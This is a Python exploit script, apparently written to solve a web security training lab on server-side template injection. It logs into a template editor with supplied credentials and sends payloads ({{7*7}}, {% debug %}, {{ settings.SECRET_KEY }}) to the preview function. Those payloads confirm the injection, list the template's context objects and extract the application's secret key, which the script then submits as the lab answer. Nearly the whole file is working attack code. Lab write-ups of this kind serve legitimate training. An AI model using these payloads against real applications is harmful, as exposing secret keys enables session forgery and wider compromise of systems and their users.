# python server_side_template_injection_solution_5.py -t https://0abf00e703b7956185b85970004f00cc.web-security-academy.net/ -u content-manager -p C0nt3ntM4n4g3r --proxy http://127.0.0.1:8080

import httpx
import re
import argparse
import urllib.parse
import html as html_lib


class ServerSideTemplateInjectionExploit:
    def __init__(self, target_url, username, password, proxy=None):
        self.url = target_url.rstrip('/')
        self.username = username
        self.password = password

        self.session = httpx.Client(
            http2=True,
            timeout=30,
            verify=False,
            proxy=proxy,
            follow_redirects=False
        )

        if proxy:
            print(f"[*] Proxy Traffic: {proxy}")

    def extract_csrf_token(self, html_text):
        """Extract CSRF token from HTML"""
        match = re.findall(r"(?<=name=\"csrf\"\svalue=\")[^\"]+", html_text)
        return match[0] if match else None

    def login(self, username, password, follow_redirects=False):
        """Login to the application"""
        login_url = f"{self.url}/login"
        res = self.session.get(login_url)
        csrf_token = self.extract_csrf_token(res.text)

        data = {
            "username": username,
            "password": password,
            "csrf": csrf_token
        }

        res = self.session.post(login_url, data=data, follow_redirects=follow_redirects)
        print(f"[*] POST /login → {res.status_code}")
        return res

    def get_first_product_id(self, follow_redirects=False):
        """Lấy productId từ trang chủ (dùng để gọi template editor)."""
        url = f"{self.url}/"
        res = self.session.get(url, follow_redirects=follow_redirects)
        match = re.findall(r'href="/product\?productId=(\d+)"', res.text)
        if match:
            product_id = int(match[0])
            print(f"[+] First product_id: {product_id}")
            return product_id
        return None

    def get_editor_csrf(self, product_id=1, follow_redirects=False):
        """Mở trang editor template để lấy CSRF token."""
        url = f"{self.url}/product/template?productId={product_id}"
        res = self.session.get(url, follow_redirects=follow_redirects)
        print(f"[*] GET /product/template?productId={product_id} → {res.status_code}")
        return self.extract_csrf_token(res.text)

    def exploit_template(self, payload, product_id=1, follow_redirects=False):
        """
        Gửi payload SSTI tới /product/template?productId=... với template-action=preview.
        Payload truyền raw vào form-data; httpx sẽ tự URL-encode.
        """
        csrf_token = self.get_editor_csrf(product_id=product_id)
        if not csrf_token:
            print("[-] Cannot find CSRF token on template editor")
            return None

        url = f"{self.url}/product/template?productId={product_id}"
        data = {
            "csrf": csrf_token,
            "template": payload,
            "template-action": "preview",
        }
        res = self.session.post(url, data=data, follow_redirects=follow_redirects)
        print(f"[*] POST /product/template (productId={product_id}) → {res.status_code}")
        return res

    def extract_preview(self, html_text):
        """Trích xuất nội dung trong <div id=preview-result>...</div> và giải mã HTML entity."""
        match = re.search(r'<div id=preview-result>(.*?)</div>', html_text, re.DOTALL)
        if match:
            return html_lib.unescape(match.group(1)).strip()
        return ""

    def submit_solution(self, flag):
        submit_url = f"{self.url}/submitSolution"
        submit_data = {'answer': flag}
        res = self.session.post(submit_url, data=submit_data)
        if res.status_code == 200:
            print("[+] Solve Lab!")
        else:
            print(f"[-] Failed Submit Flag. Status={res.status_code}")


def main():
    parser = argparse.ArgumentParser(description="Lab: Server-side template injection with information disclosure via user-supplied objects")
    parser.add_argument("-t", "--target", required=True, help="Target URL (e.g. https://xxx.web-security-academy.net)")
    parser.add_argument("-u", "--username", required=True, help="Valid username (content-manager)")
    parser.add_argument("-p", "--password", required=True, help="Valid password (C0nt3ntM4n4g3r)")
    parser.add_argument("--proxy", default=None, help="Proxy URL (e.g. http://127.0.0.1:8080)")
    args = parser.parse_args()

    exploit_bot = ServerSideTemplateInjectionExploit(
        args.target,
        args.username,
        args.password,
        args.proxy
    )

    # Step 1: Login
    print(f"\n[*] STEP 1: Login {exploit_bot.username}:{exploit_bot.password}")
    res = exploit_bot.login(exploit_bot.username, exploit_bot.password)
    if res.status_code != 302:
        print(f"[-] Login failed: {res.status_code}")
        return

    # Step 2: Lấy productId
    print(f"\n[*] STEP 2: Get first product_id")
    product_id = exploit_bot.get_first_product_id()
    if not product_id:
        print("[-] Cannot find product_id")
        return

    # Step 3: Xác nhận SSTI bằng {{7*7}}
    print(f"\n[*] STEP 3: Verify SSTI with {{{{7*7}}}}")
    res = exploit_bot.exploit_template("<p>Hurry! Only {{7*7}} left.</p>", product_id=product_id)
    if res and "49" in res.text:
        print("[+] SSTI confirmed (7*7 = 49)")
    else:
        print("[!] Cannot confirm 7*7 → inspect manually")

    # Step 4: Dùng {% debug %} để liệt kê object trong context
    print(f"\n[*] STEP 4: Run {{% debug %}} to enumerate context objects")
    res = exploit_bot.exploit_template("<p>{% debug %}</p>", product_id=product_id)
    if res:
        preview = exploit_bot.extract_preview(res.text)
        print(f"[+] Debug output (truncated):\n{preview[:500]}")

    # Step 5: Đọc SECRET_KEY từ settings
    print(f"\n[*] STEP 5: Read settings.SECRET_KEY")
    res = exploit_bot.exploit_template("{{ settings.SECRET_KEY }}", product_id=product_id)
    if res:
        preview = exploit_bot.extract_preview(res.text)
        print(f"[+] Preview: {preview}")
        # SECRET_KEY là chuỗi 32 ký tự chữ thường
        secret_match = re.search(r'\b([a-z0-9]{32})\b', preview)
        if secret_match:
            secret_key = secret_match.group(1)
            print(f"[+] SECRET_KEY = {secret_key}")
        else:
            print("[-] Cannot extract SECRET_KEY from preview")
            return

    # Step 6: Submit solution
    print(f"\n[*] STEP 6: Submit solution")
    exploit_bot.submit_solution(secret_key)
    

if __name__ == "__main__":
    main()